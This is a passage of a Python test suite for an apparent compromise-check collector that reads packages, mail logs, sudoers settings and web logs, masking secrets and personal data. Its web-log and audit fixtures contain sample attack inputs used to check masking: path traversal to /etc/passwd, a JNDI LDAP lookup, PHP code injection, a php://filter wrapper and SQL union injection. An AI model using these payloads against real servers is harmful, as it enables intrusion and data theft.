            "usr/local/lib/python3.12/dist-packages/impacket-0.11.0.dist-info/METADATA", b"x"
        )
        Path(self.root, "usr/lib/node_modules/@evil/pkg").mkdir(parents=True)
        records = collect(self.root, ["software"])
        sent = sources(records)
        self.assertIn("/etc/apt/sources.list.d/x.list", sent)
        self.assertNotIn(b"secretpw", sent["/etc/apt/sources.list.d/x.list"][1])
        self.assertNotIn("/etc/apt/keyrings/x.gpg", sent)
        [key] = named(records, "signing_key")
        self.assertEqual(len(key["data"]["sha256"]), 64)
        globals_ = {
            (r["data"]["kind"], r["data"]["name"]) for r in named(records, "global_package")
        }
        self.assertEqual(globals_, {("python", "impacket"), ("node", "@evil/pkg")})
        raw = json.dumps(records)
        self.assertNotIn("KEYBYTES", raw)

    def test_dpkg_only_installed_packages_and_the_plain_list_name(self):
        self.write(
            "var/lib/dpkg/status",
            b"Package: half\nStatus: install ok half-configured\nArchitecture: amd64\n"
            b"Version: 1\n\nPackage: tzdata\nStatus: install ok installed\n"
            b"Architecture: all\nVersion: 2\n",
        )
        self.write("var/lib/dpkg/info/tzdata.list", b"/usr/share/zoneinfo\n", age_days=3)
        records = collect(self.root, ["software"])
        [tz] = named(records, "package")
        self.assertEqual(tz["data"]["name"], "tzdata")
        self.assertAlmostEqual(tz["data"]["installed"], NOW - 3 * DAY, delta=5)

    def test_the_package_cap_holds(self):
        import sqlite3

        collector = load_collector(self.root)
        collector.MAX_PACKAGES = 1
        db = Path(self.root, "var/lib/rpm/rpmdb.sqlite")
        db.parent.mkdir(parents=True)
        connection = sqlite3.connect(db)
        connection.execute("CREATE TABLE Packages (hnum INTEGER PRIMARY KEY, blob BLOB)")
        for name in ("a", "b", "c"):
            blob = rpm_header([(1000, 6, name), (1001, 6, "1"), (1002, 6, "1")])
            connection.execute("INSERT INTO Packages (blob) VALUES (?)", (blob,))
        connection.commit()
        connection.close()
        out = io.BytesIO()
        collector.main(settings(["software"]), out=out)
        records = [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]
        self.assertEqual(len(named(records, "package")), 1)
        self.assertTrue(named(records, "listing_truncated"))

    def test_both_managers_a_pending_log_and_a_broken_database_failing_alone(self):
        import sqlite3

        db = Path(self.root, "var/lib/rpm/rpmdb.sqlite")
        db.parent.mkdir(parents=True)
        connection = sqlite3.connect(db)
        connection.execute("CREATE TABLE Packages (hnum INTEGER PRIMARY KEY, blob BLOB)")
        connection.execute("INSERT INTO Packages (blob) VALUES (?)", (b"short",))
        connection.commit()
        connection.close()
        self.write("var/lib/rpm/rpmdb.sqlite-wal", b"x" * 100)
        self.write(
            "var/lib/dpkg/status",
            b"Package: bash\nStatus: install ok installed\nArchitecture: amd64\nVersion: 5\n",
        )
        self.write("etc/yum.repos.d/x.repo", b"[x]\nbaseurl=https://repo.example/\n")
        records = collect(self.root, ["software"])
        self.assertEqual([r["data"]["name"] for r in named(records, "package")], ["bash"])
        self.assertTrue(named(records, "malformed_header"))
        self.assertEqual(named(records, "packages_pending")[0]["data"]["bytes"], 100)
        self.assertIn("/etc/yum.repos.d/x.repo", sources(records))

        Path(self.root, "var/lib/rpm/rpmdb.sqlite").write_bytes(b"not a database at all")
        records = collect(self.root, ["software"])
        [gap] = [
            r for r in named(records, "not_examined") if r["data"].get("section") == "packages"
        ]
        self.assertIn("DatabaseError", gap["data"]["reason"])
        self.assertIn("/etc/yum.repos.d/x.repo", sources(records))  # the rest still collected

    def test_egg_info_names_lib64_and_linked_keys(self):
        self.write("var/lib/dpkg/status", b"")
        self.write("usr/local/lib/python3.9/site-packages/foo-1.0-py3.9.egg-info/PKG-INFO", b"x")
        self.write("usr/local/lib64/python3.9/site-packages/bar-2.0.dist-info/METADATA", b"x")
        self.write("usr/share/keyrings/real.gpg", b"KEY")
        Path(self.root, "etc/apt/keyrings").mkdir(parents=True)
        Path(self.root, "etc/apt/keyrings/link.gpg").symlink_to("/usr/share/keyrings/real.gpg")
        records = collect(self.root, ["software"])
        names = {
            (r["data"]["name"], r["data"]["version"]) for r in named(records, "global_package")
        }
        self.assertEqual(names, {("foo", "1.0"), ("bar", "2.0")})
        keys = {r["data"]["path"]: r["data"] for r in named(records, "signing_key")}
        self.assertEqual(
            keys["/etc/apt/keyrings/link.gpg"]["sha256"],
            keys["/usr/share/keyrings/real.gpg"]["sha256"],
        )


MAIL_KEY = "ab" * 32
POSTFIX_LOG = (
    b"2026-10-28T10:00:01.000000+00:00 web01 postfix/pickup[900]: 4F1A2B3C: uid=33"
    b" from=<www-data>\n"
    b"2026-10-28T10:00:02.000000+00:00 web01 postfix/smtp[901]: 4F1A2B3C:"
    b" to=<Alice.Smith@Example.ORG>, orig_to=<alice>, relay=mx.example.org[192.0.2.25]:25,"
    b" delay=1, status=sent (250 2.0.0 Ok: queued as 99 <bob@example.net>)\n"
    b"2026-10-28T10:00:03.000000+00:00 web01 postfix/cleanup[902]: 4F1A2B3D: warning:"
    b" header Subject: Your invoice for jo@example.com from local; from=<www-data@web01>"
    b" to=<x@example.com>: replaced\n"
    b'2026-10-28T10:00:04.000000+00:00 web01 postfix/smtp[903]: 4F1A2B3E: to=<"j doe"@ex.org>,'
    b" relay=none, delay=1, status=deferred (connect to ex.org: Connection timed out)\n"
    b"2026-10-28T10:00:05.000000+00:00 web01 postfix/smtpd[904]: client=h[198.51.100.9],"
    b" sasl_username=j\xc3\xb6rg@example.org password=hunter2\n"
)
EXIM_LOG = (
    b"2026-10-28 10:00:01 1tA2b3-000ABC-DE <= www-data@web01 U=www-data P=local S=500"
    b' T="Hello from me" id=abc@web01\n'
    b"2026-10-28 10:00:02 1tA2b3-000ABC-DE => carol@example.com R=dnslookup"
    b" T=remote_smtp H=mx.example.com [192.0.2.30]\n"
    b"2026-10-28 10:00:02 1tA2b3-000ABC-DF => root <root@web01> R=local_user"
    b" T=mail_spool\n"
    b"2026-10-28 10:00:03 1tA2b3-000ABC-DG == dave@example.net R=dnslookup T=remote_smtp"
    b" defer (-44): SMTP error\n"
)


class MailTests(FixtureRoot):
    def setUp(self):
        super().setUp()
        self.collector = load_collector(self.root)
        self.key = bytes.fromhex(MAIL_KEY)

    def fp(self, local):
        return self.collector.mail_fingerprint(self.key, local).decode()

    def mask(self, line):
        counts = {}
        return self.collector.mask_mail(line, self.key, counts).decode("utf-8"), counts

    def test_addresses_become_fingerprints_with_their_domains(self):
        self.write("etc/postfix/main.cf", b"relayhost = [smtp.example.net]:587\n")
        self.write("var/log/mail.log", POSTFIX_LOG)
        records = collect(self.root, ["mail"], mail_key=MAIL_KEY)
        text = sources(records)["/var/log/mail.log"][1].decode()
        for address in ("alice", "Alice.Smith", "www-data", "bob", "jo@", "j doe", "jörg"):
            self.assertNotIn(address, text)
        self.assertIn(f"to=<{self.fp(b'alice.smith')}@example.org>", text)
        self.assertIn(f"orig_to=<{self.fp(b'alice')}>", text)
        self.assertIn(f"from=<{self.fp(b'www-data')}>", text)
        self.assertIn("uid=33", text)
        quoted = self.fp(b'"j doe"')
        self.assertIn(f"to=<{quoted}@ex.org>", text)
        self.assertIn(f"sasl_username={self.fp('jörg'.encode())}@example.org", text)
        self.assertIn("password=[MASKED:password]", text)
        # The header Postfix's checks matched is gone; the envelope stays.
        self.assertIn("header [MASKED:mail_content]; from=<", text)
        self.assertNotIn("invoice", text)
        self.assertNotIn("replaced", text)
        self.assertIn("relay=mx.example.org[192.0.2.25]:25", text)
        # The configuration is text like any other, and the manifest never
        # shows the key.
        self.assertIn("/etc/postfix/main.cf", sources(records))
        shown = records[0]["settings"]["mail_key"]
        self.assertTrue(shown.startswith("id:") and MAIL_KEY not in json.dumps(records))

    def test_exim_lines_lose_their_addresses_and_subjects(self):
        self.write("etc/exim4/update-exim4.conf.conf", b"dc_eximconfig_configtype='internet'\n")
        self.write("var/log/exim4/mainlog", EXIM_LOG)
        text = sources(collect(self.root, ["mail"], mail_key=MAIL_KEY))["/var/log/exim4/mainlog"]
        text = text[1].decode()
        self.assertIn(f"<= {self.fp(b'www-data')}@web01 U=www-data P=local", text)
        self.assertIn("T=[MASKED:mail_subject]", text)
        self.assertNotIn("Hello", text)
        self.assertIn(f"=> {self.fp(b'carol')}@example.com R=dnslookup T=remote_smtp", text)
        self.assertIn(f"=> {self.fp(b'root')} <{self.fp(b'root')}@web01>", text)
        self.assertIn(f"== {self.fp(b'dave')}@example.net", text)

    def test_the_journal_s_mail_messages_are_fingerprinted(self):
        self.write("usr/bin/journalctl", MAIL_JOURNALCTL).chmod(0o755)
        records = collect(self.root, ["mail"], days=1, mail_key=MAIL_KEY)
        ((start, content, _),) = [v for k, v in sources(records).items() if "journalctl" in k]
        self.assertEqual(start["meta"]["argv"][-1], "SYSLOG_FACILITY=2")
        entry = json.loads(content.splitlines()[-1])
        self.assertEqual(entry["MESSAGE"], f"1A: to=<{self.fp(b'eve')}@example.com>, status=sent")
        self.assertEqual(entry["SYSLOG_IDENTIFIER"], "postfix/smtp")

    def test_without_a_key_no_mail_log_is_sent(self):
        self.write("var/log/mail.log", POSTFIX_LOG)
        self.write("usr/bin/journalctl", MAIL_JOURNALCTL).chmod(0o755)
        records = collect(self.root, ["mail"])
        self.assertEqual(sources(records), {})
        self.assertTrue(named(records, "mail_logs_withheld"))

    def test_the_controller_s_reason_for_no_key_is_recorded(self):
        records = collect_with(self.root, ["mail"], mail_key_withheld="sudo logs its input")
        [withheld] = named(records, "mail_logs_withheld")
        self.assertEqual(withheld["data"]["reason"], "sudo logs its input")

    def test_sudoers_says_whether_sudo_logs_its_input(self):
        self.write("etc/sudoers", b"root ALL=(ALL) ALL\n#includedir /etc/sudoers.d\n")
        self.write("etc/sudoers.d/ops", b"Defaults:ops !log_input\n")
        [found] = named(collect(self.root, ["sudoers"]), "sudo_input_logging")
        self.assertEqual(found["data"]["state"], "off")
        self.write("etc/sudoers.d/audit", b"Defaults log_input\n")
        [found] = named(collect(self.root, ["sudoers"]), "sudo_input_logging")
        self.assertEqual(found["data"]["state"], "on")
        Path(self.root, "etc/sudoers.d/audit").unlink()
        self.write("etc/sudoers.d/big", b"# x\n" * 300000)  # over 1 MiB: not read whole
        [found] = named(collect(self.root, ["sudoers"]), "sudo_input_logging")
        self.assertEqual(found["data"]["state"], "unknown")
        Path(self.root, "etc/sudoers.d/big").unlink()
        Path(self.root, "etc/sudoers").unlink()  # sudo reads its rules elsewhere
        [found] = named(collect(self.root, ["sudoers"]), "sudo_input_logging")
        self.assertEqual(found["data"]["state"], "unknown")

    def test_device_nodes_say_which_device(self):
        collector = load_collector(self.root)
        info = os.stat("/dev/null")
        walk = collector.Walk(collector.Run(None, json.loads(settings([])), 1e12), "/", max_depth=0)
        entry = walk._entry("/x", info)
        self.assertEqual(entry["device"], [1, 3])

    def directory_sudo(self, listing, status=0, nss=b"files sss", sssd=True, warn=b"", extra=b""):
        self.write("etc/sudoers", b"root ALL=(ALL) ALL\n" + extra)
        self.write("etc/nsswitch.conf", b"sudoers: " + nss + b"\n")
        Path(self.root, "listing").write_bytes(listing)
        script = b"#!/bin/sh\ncat " + str(Path(self.root, "listing")).encode() + b"\n"
        if warn:
            script += b"echo '" + warn + b"' >&2\n"
        self.write("usr/bin/sudo", script + b"exit %d\n" % status).chmod(0o755)
        pipe = Path(self.root, "var/lib/sss/pipes/sudo")
        if not sssd and pipe.exists():
            pipe.unlink()
        if sssd and not pipe.exists():
            pipe.parent.mkdir(parents=True, exist_ok=True)
            server = socket.socket(socket.AF_UNIX)
            server.bind(str(pipe))
            self.addCleanup(server.close)
            self.write("run/sssd.pid", b"%d\n" % os.getpid())
            Path(self.root, f"proc/{os.getpid()}").mkdir(parents=True, exist_ok=True)
        os.environ["SUDO_USER"] = "scanner"
        self.addCleanup(os.environ.pop, "SUDO_USER", None)
        [found] = named(collect(self.root, ["sudoers"]), "sudo_input_logging")
        return found["data"]

    def test_directory_rules_are_asked_of_sudo(self):
        found = self.directory_sudo(SUDO_LIST)
        self.assertEqual((found["state"], found["directory_lookup"]), ("off", "off"))
        self.assertEqual(found["lookup_command"]["argv"][1:], ["-n", "-ll", "-U", "scanner"])
        self.assertTrue(found["lookup_command"]["executable_sha256"])
        on = SUDO_LIST.replace(b"!authenticate", b"!authenticate, log_input")
        self.assertEqual(self.directory_sudo(on)["state"], "on")
        on = SUDO_LIST.replace(b"env_reset", b"env_reset, log_stdin")
        self.assertEqual(self.directory_sudo(on)["state"], "on")
        on = (
            SUDO_LIST
            + b"\nRunas and Command-specific defaults for scanner:\n"
            + b"    Defaults!/usr/bin/python3 log_input\n"
        )
        self.assertEqual(self.directory_sudo(on)["state"], "on")
        off = SUDO_LIST.replace(b"!authenticate", b"!authenticate, !log_input")
        self.assertEqual(self.directory_sudo(off)["state"], "off")

    def test_sudo_rs_and_header_less_listings_are_read(self):
        sudo_rs = SUDO_LIST.split(b"\n\n", 1)[1]  # no "Matching Defaults" header
        self.assertEqual(self.directory_sudo(sudo_rs)["state"], "off")
        tagged = sudo_rs.replace(b"!authenticate", b"!authenticate, log_input")
        self.assertEqual(self.directory_sudo(tagged)["state"], "on")

    def test_a_lookup_that_proves_nothing_is_unknown(self):
        cases = [
            (dict(listing=SUDO_LIST, status=1), "exit status 1"),
            (dict(listing=b"sudo: something else entirely"), "not a sudo listing"),
            (dict(listing=SUDO_LIST + b"    Commands:\n" + b"x" * 300000), "too long"),
            (dict(listing=SUDO_LIST, warn=b"sudo: unable to load sss"), "warned"),
            (dict(listing=SUDO_LIST, sssd=False), "responder"),
            (dict(listing=FILES_LIST, nss=b"files ldap"), "no rule came from LDAP"),
            (dict(listing=SUDO_LIST, extra=b"Defaults mail_always\n"), "not looked up"),
        ]
        for kwargs, why in cases:
            found = self.directory_sudo(**kwargs)
            self.assertEqual(found["state"], "unknown", why)
            self.assertIn(why, found["directory_lookup"])
        found = self.directory_sudo(
            SUDO_LIST.replace(b"LDAP Role", b"LDAP Role"), nss=b"files ldap"
        )
        self.assertEqual(found["state"], "off")  # the listing names an LDAP role

    def test_the_lookup_asks_for_the_account_that_ran_the_collector(self):
        collector = load_collector(self.root)
        calls = []

        def capture(run, name, args, **kwargs):
            calls.append((name, args))
            return {"status": 0, "output": SUDO_LIST, "output_cut": False, "stderr": ""}

        collector.capture_command = capture
        collector.sssd_answering = lambda: True
        for account in ("scanner", "scanner@corp.example.com", "CORP\\scanner"):
            os.environ["SUDO_USER"] = account
            self.addCleanup(os.environ.pop, "SUDO_USER", None)
            self.assertEqual(collector.sudo_directory_lookup(None, ["sss"])[0], "off")
            self.assertEqual(calls[-1], ("sudo", ["-n", "-ll", "-U", account]))
        os.environ["SUDO_USER"] = "-x"  # never an option
        self.assertIn("not run under sudo", collector.sudo_directory_lookup(None, ["sss"])[0])

    def test_a_bad_key_is_refused(self):
        records = collect(self.root, ["mail"], mail_key="NOT-HEX")
        self.assertEqual(records[-1]["status"], "refused")
        self.assertNotIn("NOT-HEX", json.dumps(records[0]["settings"]))

    def test_only_mail_configuration_is_read_never_lookup_tables(self):
        self.write("etc/postfix/main.cf", b"smtp_sasl_password_maps = hash:/etc/postfix/sasl\n")
        self.write("etc/postfix/sasl_passwd", b"[smtp.example.net] user:pw\n")
        self.write("etc/exim4/passwd.client", b"*:user:pw\n")
        self.write("etc/exim4/conf.d/router/200_smarthost", b"route_list = * relay.example\n")
        sent = sources(collect(self.root, ["mail"], mail_key=MAIL_KEY))
        self.assertIn("/etc/postfix/main.cf", sent)
        self.assertIn("/etc/exim4/conf.d/router/200_smarthost", sent)
        self.assertFalse([name for name in sent if "passw" in name])

    def test_queues_are_counted_from_the_spool_never_read(self):
        self.write("etc/postfix/main.cf", b"queue_directory = /var/spool/pf\n")
        for name in ("deferred/A/A1", "deferred/B/B2", "deferred/B/B3", "active/C4"):
            self.write("var/spool/pf/" + name, b"secret message body")
        self.write("etc/exim4/update-exim4.conf.conf", b"")
        self.write("var/spool/exim4/input/1tA-H", b"")
        self.write("var/spool/exim4/input/1tA-D", b"body")
        records = collect(self.root, ["mail"], mail_key=MAIL_KEY)
        queues = {r["data"]["server"]: r["data"] for r in named(records, "mail_queue")}
        self.assertEqual(queues["postfix"]["directory"], "/var/spool/pf")
        self.assertEqual(queues["postfix"]["queues"], {"active": 1, "deferred": 3})
        self.assertEqual(queues["exim"]["queues"], {"input": 1})
        self.assertNotIn(b"secret message body", json.dumps(records).encode())

    def test_review_cases_leave_no_local_part(self):
        cases = {
            # VERP: everything before the @ is the local part.
            b"from=<list-bounces+alice=example.com@lists.org>": [b"alice"],
            b"to=<=?utf-8?q?alice?=@x.org>": [b"alice"],
            b'to=<"a\\"b"@x.org>': [b"a\\"],
            b"to=<a(comment)lice@x.org>": [b"comment", b"lice"],
            b"to=<alice@>": [b"alice"],
            # Exim through syslog: the subject and a bare local delivery.
            b'web01 exim[1]: 1tA2b3-000ABC-DE <= h@x U=www-data P=local T="Secret merger plans"': [
                b"Secret",
                b"merger",
            ],
            b"web01 exim[1]: 1tA2b3-000ABC-DF => bob R=local_user T=mail_spool": [b"bob"],
            b"postfix/smtpd[1]: client=h[192.0.2.1], sasl_method=PLAIN, sasl_username=alice": [
                b"alice"
            ],
            b"1tA2b3-000ABC-DE <= x@y A=plain:alice P=esmtpa": [b"alice"],
            b"user=<alice>, rip=192.0.2.1": [b"alice"],
            b'status=bounced (unknown user: "alice")': [b"alice"],
            b"status=bounced (host mx[192.0.2.2] said: 550 5.1.1 alice... User unknown"
            b" (in reply to RCPT TO command))": [b"alice"],
            # Text in a matched header can't pass for the envelope.
            b"4F1A: warning: header Subject: x from local; from=<top secret> to=<y>"
            b" from local; from=<a@b.org> to=<c@d.org>": [b"top", b"y>"],
            b"4F1A: warning: header Subject: hi; from=<top secret merger plan>"
            b" proto=Board-only from local; from=<a@b.org> to=<c@d.org>": [
                b"secret",
                b"Board",
            ],
        }
        for line, secrets in cases.items():
            masked, _ = self.mask(line)
            for secret in secrets:
                self.assertNotIn(secret.decode(), masked, line)
        masked, _ = self.mask(b"to=<list-bounces+alice=example.com@lists.org>")
        self.assertEqual(masked, f"to=<{self.fp(b'list-bounces+alice=example.com')}@lists.org>")
        masked, _ = self.mask(b"sasl_username=jo@example.org")
        self.assertEqual(masked, f"sasl_username={self.fp(b'jo')}@example.org")

    def test_addresses_are_fingerprinted_before_secrets_are_masked(self):
        self.write(
            "var/log/mail.log",
            b"Oct 28 10:00:01 web01 postfix/smtp[1]: 4F: to=<bob-apikey=1@example.com>\n",
        )
        text = sources(collect(self.root, ["mail"], mail_key=MAIL_KEY))["/var/log/mail.log"][1]
        self.assertNotIn(b"bob", text)
        self.assertIn(self.fp(b"bob-apikey=1").encode() + b"@example.com", text)

    def test_other_programs_lines_are_not_sent(self):
        self.write(
            "var/log/mail.log",
            b"Oct 28 10:00:01 web01 dovecot: imap-login: Login: user=<alice>, subject=Secret\n"
            b"Oct 28 10:00:02 web01 postfix/qmgr[2]: 4F: removed\n",
        )
        self.write("usr/bin/journalctl", OTHER_JOURNALCTL).chmod(0o755)
        sent = sources(collect(self.root, ["mail"], days=1, mail_key=MAIL_KEY))
        text = b"".join(content for _, content, _ in sent.values())
        self.assertNotIn(b"Secret", text)
        self.assertNotIn(b"dovecot", text)
        self.assertIn(b"postfix/qmgr[2]: 4F: removed", text)

    def test_mail_configuration_addresses_are_fingerprinted_or_marked(self):
        self.write("etc/postfix/main.cf", b"always_bcc = ceo@example.com\n")
        text = sources(collect(self.root, ["mail"], mail_key=MAIL_KEY))["/etc/postfix/main.cf"][1]
        self.assertEqual(text, f"always_bcc = {self.fp(b'ceo')}@example.com\n".encode())
        text = sources(collect(self.root, ["mail"]))["/etc/postfix/main.cf"][1]
        self.assertEqual(text, b"always_bcc = [MASKED:mail_address]@example.com\n")

    def test_a_long_line_is_masked_in_linear_time(self):
        began = time.monotonic()
        masked, _ = self.mask(b"a" * 500000 + b"@x.org " + b"b" * 500000)
        self.assertLess(time.monotonic() - began, 2)
        self.assertNotIn("aaaa", masked)
        began = time.monotonic()
        self.mask(b'"' * 200000 + b"@" * 1000)
        self.assertLess(time.monotonic() - began, 2)

    def test_masking_cases(self):
        cases = {
            b"to=<o'brien@x.org>": f"to=<{self.fp(b'o' + bytes([39]) + b'brien')}@x.org>",
            b"see 'amy@x.org'.": f"see '{self.fp(b'amy')}@x.org'.",
            b"to=<a@[192.0.2.1]>": f"to=<{self.fp(b'a')}@[192.0.2.1]>",
            b"from=<>": "from=<>",
            b"helo=<web01>": "helo=<web01>",
            b"x: to=<bob@Mail.Example.COM.>,": f"x: to=<{self.fp(b'bob')}@mail.example.com.>,",
        }
        for line, expected in cases.items():
            self.assertEqual(self.mask(line)[0], expected, line)
        # The same address, whatever its case, gives the same fingerprint.
        self.assertEqual(self.fp(b"Bob"), self.fp(b"bob"))


SUDO_LIST = b"""Matching Defaults entries for scanner on web01:
    env_reset, mail_badpass, secure_path=/usr/sbin\\:/usr/bin

User scanner may run the following commands on web01:

LDAP Role: compromise-checker
    RunAsUsers: root
    Options: !authenticate
    Commands:
\t/usr/bin/python3 -I -B -
"""
FILES_LIST = SUDO_LIST.replace(b"LDAP Role: compromise-checker", b"Sudoers entry: /etc/sudoers")
OTHER_JOURNALCTL = b"""#!/bin/sh
printf '{"MESSAGE":"Login: user=<alice>, subject=Secret","SYSLOG_IDENTIFIER":"dovecot"}\\n'
printf '{"MESSAGE":"4F: removed","SYSLOG_IDENTIFIER":"postfix/qmgr"}\\n'
exit 0
"""
MAIL_JOURNALCTL = b"""#!/bin/sh
printf '{"MESSAGE":"args %s"}\\n' "$*"
printf '{"MESSAGE":"1A: to=<eve@example.com>, status=sent","SYSLOG_IDENTIFIER":"postfix/smtp"}\\n'
exit 0
"""


NGINX_ACCESS = (
    b'203.0.113.9 - - [28/Oct/2026:10:00:01 +0000] "GET /shop?item=42&token=s3cr3t HTTP/1.1"'
    b' 200 512 "https://ref.example/page?user=alice" "Mozilla/5.0 ' + b"x" * 400 + b'"\n'
    b'203.0.113.9 - - [28/Oct/2026:10:00:02 +0000] "GET /x?f=../../etc/passwd&c=%24%7Bjndi:ldap'
    b'://e%7D HTTP/1.1" 404 0 "-" "curl/8"\n'
)
NGINX_ERROR = (
    b"2026/10/28 10:00:03 [error] 77#77: *5 open() failed, client: 198.51.100.4, server: x,"
    b' request: "GET /a.php?id=5 HTTP/1.1", referrer: "https://ref.example/p?q=secret"\n'
)
AUDIT_EXEC = (
    b"type=SYSCALL msg=audit(%d.100:701): arch=c000003e syscall=59 success=yes exit=0"
    b' ppid=900 pid=901 auid=4294967295 uid=33 gid=33 euid=33 ses=4294967295 comm="sh"'
    b' exe="/usr/bin/dash" key="cc-web-exec"\n'
    b'type=EXECVE msg=audit(%d.100:701): argc=3 a0="sh" a1="-c" a2=6D7973716C202D7053336372657420'
    b"2D65202273656C6563742031220A\n"
    b'type=CWD msg=audit(%d.100:701): cwd="/var/www/html"\n'
    b"type=SYSCALL msg=audit(%d.200:702): arch=c000003e syscall=59 success=yes exit=0"
    b' ppid=1 pid=902 auid=1000 uid=1000 gid=1000 euid=1000 ses=3 comm="ls" exe="/usr/bin/ls"\n'
    b'type=EXECVE msg=audit(%d.200:702): argc=1 a0="ls"\n'
    b"type=SYSCALL msg=audit(%d.300:703): arch=c000003e syscall=59 success=yes exit=0"
    b' ppid=900 pid=903 auid=4294967295 uid=33 gid=33 euid=33 ses=4294967295 comm="cat"'
    b' exe="/usr/bin/cat"\n'
    b'type=EXECVE msg=audit(%d.300:703): argc=2 a0="cat" a1_len=8 a1[0]=2F657463 a1[1]=2F706173\n'
)


class WebTests(FixtureRoot):
    def setUp(self):
        super().setUp()
        self.collector = load_collector(self.root)
        self.write(
            "etc/passwd",
            b"root:x:0:0::/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\n"
            b"jch:x:1000:1000::/home/jch:/bin/bash\n",
        )
        self.write("etc/group", b"sudo:x:27:jch\n")

    def run_web(self, **extra):
        records = collect_with(self.root, ["web_logs"], **extra)
        return records, sources(records)

    def mask(self, line):
        return self.collector.mask_web(line, {}).decode()

    def test_error_logs_always_access_logs_only_when_chosen(self):
        self.write("var/log/nginx/access.log", NGINX_ACCESS)
        self.write("var/log/nginx/error.log", NGINX_ERROR)
        records, sent = self.run_web()
        self.assertEqual(sorted(sent), ["/var/log/nginx/error.log"])
        [summary] = named(records, "web_logs_summary")
        self.assertEqual((summary["data"]["access_found"], summary["data"]["access_sent"]), (1, 0))
        records, sent = self.run_web(web_access_logs=True)
        self.assertEqual(sorted(sent), ["/var/log/nginx/access.log", "/var/log/nginx/error.log"])

    def test_queries_and_referrers_are_masked_agents_cut(self):
        self.write("var/log/nginx/access.log", NGINX_ACCESS)
        self.write("var/log/nginx/error.log", NGINX_ERROR)
        _, sent = self.run_web(web_access_logs=True)
        access = sent["/var/log/nginx/access.log"][1].decode()
        for secret in ("42", "s3cr3t", "alice", "user=", "/page", "jndi:ldap", "passwd"):
            self.assertNotIn(secret, access)
        self.assertIn("/shop?item=[MASKED:value]&token=[MASKED:value]", access)
        self.assertIn('"https://ref.example/[MASKED:referrer]"', access)
        self.assertIn("f=[MASKED:exploit:traversal]&c=[MASKED:exploit:jndi]", access)
        self.assertIn("x" * 200, access)
        self.assertNotIn("x" * 300, access)
        self.assertIn("[cut]", access)
        error = sent["/var/log/nginx/error.log"][1].decode()
        self.assertIn('request: "GET /a.php?id=[MASKED:value] HTTP/1.1"', error)
        self.assertIn('referrer: "https://ref.example/[MASKED:referrer]"', error)
        self.assertIn("client: 198.51.100.4", error)  # visitors' addresses are kept

    def test_masking_cases(self):
        cases = {
            b"GET /p?<?php system($_GET[1]);?> HTTP/1.1": "GET /p?[MASKED:exploit:php_code]",
            b"GET /p?x=php://filter/resource=x HTTP/1.1": "x=[MASKED:exploit:php_wrapper]",
            b"GET /p?x=a%253B%2520sh HTTP/1.1": "x=[MASKED:exploit:shell]",
            b"GET /p?x=a%00 HTTP/1.1": "x=[MASKED:exploit:nul]",
            b"GET /p?q=1+union+select+2 HTTP/1.1": "q=[MASKED:exploit:sql]",
            b"GET /p?a=&b HTTP/1.1": "a=&[MASKED:value]",
        }
        for line, expected in cases.items():
            self.assertIn(expected, self.mask(line), line)

    def test_configured_log_paths_are_found(self):
        self.write(
            "etc/nginx/nginx.conf",
            b"http {\n  access_log /var/log/site/visits.log combined;\n"
            b"  error_log /var/log/site/oops.log warn;\n  access_log syslog:server=x;\n}\n",
        )
        self.write("var/log/site/visits.log", NGINX_ACCESS)
        self.write("var/log/site/visits.log.1", NGINX_ACCESS, age_days=1)
        self.write("var/log/site/oops.log", NGINX_ERROR)
        self.write("var/log/site/unrelated.log", b"not a web log\n")
        _, sent = self.run_web(web_access_logs=True)
        self.assertIn("/etc/nginx/nginx.conf", sent)
        logs = sorted(n for n in sent if n.startswith("/var/log"))
        self.assertEqual(
            logs,
            ["/var/log/site/oops.log", "/var/log/site/visits.log", "/var/log/site/visits.log.1"],
        )

    def test_program_starts_by_web_accounts_masked(self):
        now = int(NOW)
        self.write("var/log/audit/audit.log", AUDIT_EXEC % ((now,) * 7))
        records, _ = self.run_web()
        starts = [r["data"] for r in named(records, "exec_record")]
        self.assertEqual([s["pid"] for s in starts], [901, 903])  # not jch's ls
        first = starts[0]
        self.assertEqual(
            (first["uid"], first["exe"], first["cwd"]), (33, "/usr/bin/dash", "/var/www/html")
        )
        self.assertIn("mysql -p[MASKED:mysql_password]", first["argv"])
        self.assertNotIn("S3cret", json.dumps(records))
        self.assertEqual(starts[1]["argv"], "cat /etc/pas")  # an argument in pieces
        # More accounts with the opt-in: jch is in sudo, so "privileged" has him.
        records, _ = self.run_web(exec_records="privileged")
        self.assertEqual(len(named(records, "exec_record")), 3)
        records, _ = self.run_web(exec_records="all")
        self.assertEqual(len(named(records, "exec_record")), 3)

    def test_older_program_starts_and_no_audit_log(self):
        old = int(NOW - 40 * DAY)
        self.write("var/log/audit/audit.log", AUDIT_EXEC % ((old,) * 7))
        records, _ = self.run_web()
        self.assertEqual(named(records, "exec_record"), [])
        Path(self.root, "var/log/audit/audit.log").unlink()
        records, _ = self.run_web()
        self.assertTrue(named(records, "exec_records_unavailable"))

    def test_linked_sites_are_read_and_their_logs_found(self):
        self.write(
            "etc/apache2/sites-available/shop.conf",
            b"CustomLog /var/log/vhosts/shop.log combined\nErrorLog /var/log/vhosts/shop-err.log\n",
        )
        Path(self.root, "etc/apache2/sites-enabled").mkdir(parents=True)
        Path(self.root, "etc/apache2/sites-enabled/shop.conf").symlink_to(
            "../sites-available/shop.conf"
        )
        self.write("var/log/vhosts/shop.log", NGINX_ACCESS)
        self.write("var/log/vhosts/shop-err.log", NGINX_ERROR)
        _, sent = self.run_web(web_access_logs=True)
        self.assertIn("/etc/apache2/sites-available/shop.conf", sent)
        self.assertIn("/var/log/vhosts/shop.log", sent)
        self.assertIn("/var/log/vhosts/shop-err.log", sent)

    def test_access_logs_never_pass_as_error_logs(self):
        self.write(
            "etc/nginx/nginx.conf",
            b"error_log /var/log/nginx/shop;\naccess_log /var/log/nginx/shop.access.log;\n",
        )
        self.write("var/log/nginx/shop", NGINX_ERROR)
        self.write("var/log/nginx/shop.access.log", NGINX_ACCESS)
        self.write("var/log/nginx/shop.access.log.1", NGINX_ACCESS)  # a rotated copy
        self.write("var/log/nginx/site-errors-and-access.log", NGINX_ACCESS)
        self.write("var/log/nginx/requests.log", NGINX_ACCESS)
        _, sent = self.run_web()
        self.assertEqual(sorted(n for n in sent if n.startswith("/var")), ["/var/log/nginx/shop"])

    def test_other_formats_keep_no_referrer_path_and_cut_agents(self):
        agent = "Ö" * 300
        cases = [
            # Apache's vhost_combined.
            'shop.example:443 203.0.113.9 - - [28/Oct/2026:10:00:01 +0000] "GET / HTTP/1.1" 200 5'
